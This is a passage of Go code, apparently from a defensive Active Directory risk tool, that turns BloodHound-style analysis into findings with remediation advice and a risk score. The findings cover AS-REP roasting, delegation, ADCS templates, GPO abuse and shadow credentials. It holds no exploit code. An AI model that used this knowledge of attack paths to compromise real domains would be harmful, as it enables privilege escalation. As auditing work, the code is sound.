			Title:       "AS-REP roastable accounts",
			Description: fmt.Sprintf("%d accounts without pre-authentication", len(asreproastable)),
			Severity:    RiskHigh,
			Nodes:       names,
			Remediation: "Enable Kerberos pre-authentication for all accounts",
		})
	}
	if len(delegation) > 0 {
		findings = append(findings, RiskFinding{
			Title:       "Delegation issues",
			Description: fmt.Sprintf("%d delegation configurations found", len(delegation)),
			Severity:    RiskMedium,
			Remediation: "Review and restrict delegation configurations, prefer RBCD over unconstrained",
		})
	}
	if len(adcs) > 0 {
		findings = append(findings, RiskFinding{
			Title:       "ADCS vulnerabilities",
			Description: fmt.Sprintf("%d vulnerable certificate templates", len(adcs)),
			Severity:    RiskCritical,
			Remediation: "Review certificate template permissions and EKU settings",
		})
	}
	if len(gpoAbuse) > 0 {
		findings = append(findings, RiskFinding{
			Title:       "GPO abuse paths",
			Description: fmt.Sprintf("%d GPOs with exploitable permissions", len(gpoAbuse)),
			Severity:    RiskHigh,
			Remediation: "Restrict GPO edit permissions to Tier 0 administrators",
		})
	}
	if len(shadowCreds) > 0 {
		findings = append(findings, RiskFinding{
			Title:       "Shadow credential targets",
			Description: fmt.Sprintf("%d objects with writable msDS-KeyCredentialLink", len(shadowCreds)),
			Severity:    RiskHigh,
			Remediation: "Audit GenericWrite and GenericAll ACEs on user/computer objects",
		})
	}

	score := 100.0
	score -= float64(len(kerberoastable)) * 3
	score -= float64(len(asreproastable)) * 3
	score -= float64(len(delegation)) * 2
	score -= float64(len(adcs)) * 5
	score -= float64(len(gpoAbuse)) * 4
	score -= float64(len(shadowCreds)) * 2
	if score < 0 {
		score = 0
	}

	level := RiskLow
	switch {
	case score < 30:
		level = RiskCritical
	case score < 50:
		level = RiskHigh
	case score < 75:
		level = RiskMedium
	}

	return &ADRiskReport{
		OverallScore:        score,
		RiskLevel:           level,
		PathsToDA:           len(pathsToDA),
		ShortestPathCost:    shortestCost,
		Kerberoastable:      len(kerberoastable),
		ASREPRoastable:      len(asreproastable),
		DelegationIssues:    len(delegation),
		ADCSVulnerabilities: len(adcs),
		GPOIssues:           len(gpoAbuse),
		ShadowCredTargets:   len(shadowCreds),
		ACLIssues:           len(shadowCreds),
		Findings:            findings,
		GeneratedAt:         time.Now(),
	}
}

// EdgeRelations returns all supported BloodHound edge types.
func EdgeRelations() []string {
	out := make([]string, len(edgeRelations))
	copy(out, edgeRelations)
	return out
}
